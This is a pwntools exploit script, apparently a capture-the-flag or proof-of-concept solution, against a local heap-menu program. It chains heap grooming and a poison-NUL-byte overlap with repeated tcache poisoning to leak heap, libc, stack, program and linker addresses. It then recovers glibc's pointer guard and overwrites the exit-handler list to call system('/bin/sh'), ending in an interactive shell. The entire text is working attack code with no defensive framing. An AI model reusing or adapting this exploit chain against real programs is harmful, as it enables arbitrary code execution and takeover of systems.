from pwn import *

elf = context.binary = ELF("poc", checksec=False)
context.log_level = 'info'

def start(argv=[], *a, **kw):
    if args.REMOTE:
        return remote("localhost", 1337)
    else:
        return process(elf.path)

gdbscript = '''
init-pwndbg
continue
'''.format(**locals())

io = start()

def ror64(x, n):
    return ((x >> n) | (x << (64 - n))) & (1 << 64) - 1

rol = lambda val, r_bits, max_bits: \
    (val << r_bits%max_bits) & (2**max_bits-1) | \
    ((val & (2**max_bits-1)) >> (max_bits-(r_bits%max_bits)))

def rol64(x, n):
    return rol(x, n, 64)

def ptr_mangle(decrypted, cookie):
    return rol64(decrypted ^ cookie, 0x11)

def get_cookie(encrypted, decrypted):
    return ror64(encrypted, 0x11) ^ decrypted

def mangle(target, heap):
    return target ^ (heap >> 12)

def malloc(index: int, size: int):
    io.sendlineafter(b"> ", str(1).encode())
    io.sendlineafter(b"> ", str(index).encode())
    io.sendlineafter(b"> ", str(size).encode())

def free(index: int):
    io.sendlineafter(b"> ", str(2).encode())
    io.sendlineafter(b"> ", str(index).encode())
    
def read(index: int) -> bytes:
    io.sendlineafter(b"> ", str(3).encode())
    io.sendlineafter(b"> ", str(index).encode())
    io.recvuntil(b"Data: ")
    return io.recvline().strip()
    
def write(index: int, data: bytes):
    io.sendlineafter(b"> ", str(4).encode())
    io.sendlineafter(b"> ", str(index).encode())
    io.sendafter(b"> ", data)

def exit():
    io.sendlineafter(b"> ", str(5).encode())
    io.sendlineafter(b"Exiting...", b"/usr/games/cowsay Hello, World!")

def heap_feng_shui():

    # pad
    malloc(19, 0xd50)

    # prev, victim, guard
    malloc(0, 0x508)
    malloc(1, 0x4f0)
    malloc(2, 0x10)

    # pad due to leaked heap address otherwise
    # containing 0x0a which terminates puts
    malloc(18, 0x1000)

    # a, guard, b, guard
    malloc(3, 0x4f0)
    malloc(4, 0x10)
    malloc(5, 0x510)
    malloc(6, 0x10)

    # free(a), free(b), free(prev)
    free(3)
    free(5)
    free(0)
    
    # sort bins
    malloc(7, 0x1000)

    # prev2, b2
    malloc(0, 0x508)
    malloc(5, 0x510)
    
    # heap leak
    return u64(read(5).ljust(8, b"\x00")) - 0x2a30

banner = []
for i in range(10):
    banner.append(io.recvline()[:-1].decode())

while True:
    heap = heap_feng_shui()
    
    if hex(heap)[10:-3] == "f":
        if args.GDB:
            gdb.attach(elf.path, gdbscript=gdbscript)
        for ln in banner:
            print(ln)
        print("[!] Heap base is", hex(heap))
        break
    
    io.close()
    io = start()

write(5, b"\x00")
print("[~] b->fd == *fake_chunk")

# a2
malloc(3, 0x4f0)

# libc leak
libc = u64(read(3).ljust(8, b"\x00")) - 0x210f50
print("[!] Libc base is", hex(libc))

# free(a2), free(victim)
free(3)
free(1)

# a3 
malloc(3, 0x4f0)

# *fake_chunk
p = p64(0)
p += b"\x00"

write(3, p)
print("[~] a->bk == *fake_chunk")

# victim2
malloc(1, 0x4f0)

# fake chunk
p = p64(heap + 0x2a30)              # *a 
p += p64(0x501)                     # size
p += p64(heap + 0x2a30)             # fd->bk == a->bk == *fake_chunk
p += p64(heap + 0x2f50)             # bk->fd == b->fd == *fake_chunk 
p += b"\x00" * (0x500 - len(p))     # pad
p += p64(0x500)                     # victim prev_size

write(0, p)

print("[~] Poison NUL byte " + chr(128163))

free(1)

# tcache poison 
print("[~] Tcache poisoning __libc_argv")

malloc(8, 0x58)
malloc(9, 0x58)
free(9)
free(8)

home = heap + 0x1010
target = mangle(libc + 0x2116e0, home) # __libc_argv

p = p64(0)
p += p64(0x61)
p += p64(target)
p = p[:-1]

write(0, p)

malloc(8, 0x58)
malloc(9, 0x58)

stack = u64(read(9).ljust(8, b"\x00"))
print("[!] Stack at", hex(stack))

# tcache poison x2
print("[~] Tcache poisoning _start saved rip")

free(8)
malloc(8, 0x58)
malloc(10, 0x58)
free(10)
free(8)

home = heap + 0x1010
target = mangle(stack - 0x48, home) # _start on stack

p = p64(0)
p += p64(0x61)
p += p64(target)
p = p[:-1]

write(0, p)

malloc(8, 0x58)
malloc(10, 0x58)

pie = u64(read(10).ljust(8, b"\x00")) - 0x11c0
print("[!] Program base is", hex(pie)) 

# tcache poison x3
print("[~] Tcache poisoning chunk array")

free(8)
malloc(8, 0x58)
malloc(11, 0x58)
free(11)
free(8)

home = heap + 0x1010
target = mangle(pie + 0x4060, home) # _start on stack

p = p64(0)
p += p64(0x61)
p += p64(target)
p = p[:-1]

write(0, p)

malloc(8, 0x58)
malloc(11, 0x58)

print("[!] Arbitrary read/write through chunk array")

# ld leak
target = libc + 0x2116b8 + 1 # __nptl_rtld_global
write(11, p64(target))
ld = (u64(read(0).ljust(8, b"\x00")) << 8) - 0x3c000
print("[!] Linker base is", hex(ld))

# leak mangled _dl_fini
target = libc + 0x212018
write(11, p64(target))

mangled_dl_fini = u64(read(0))
print("[!] Mangled _dl_fini is", hex(mangled_dl_fini))

_dl_fini = ld + 0x5160
pointer_guard = get_cookie(mangled_dl_fini, _dl_fini)
print("[!] pointer_guard is", hex(pointer_guard))

system = libc + 0x5c110
binsh = libc + 0x1d84ab # "/bin/sh"

mangled_system = ptr_mangle(system, pointer_guard)

# overwriting initial
print("[~] Overwriting initial object")
target = libc + 0x212000 # initial
write(11, p64(target))

p = p64(0)
p += p64(1)
p += p64(4)
p += p64(mangled_system)
p += p64(binsh)

write(0, p)

print("[~] Exiting...")

exit()

io.interactive()
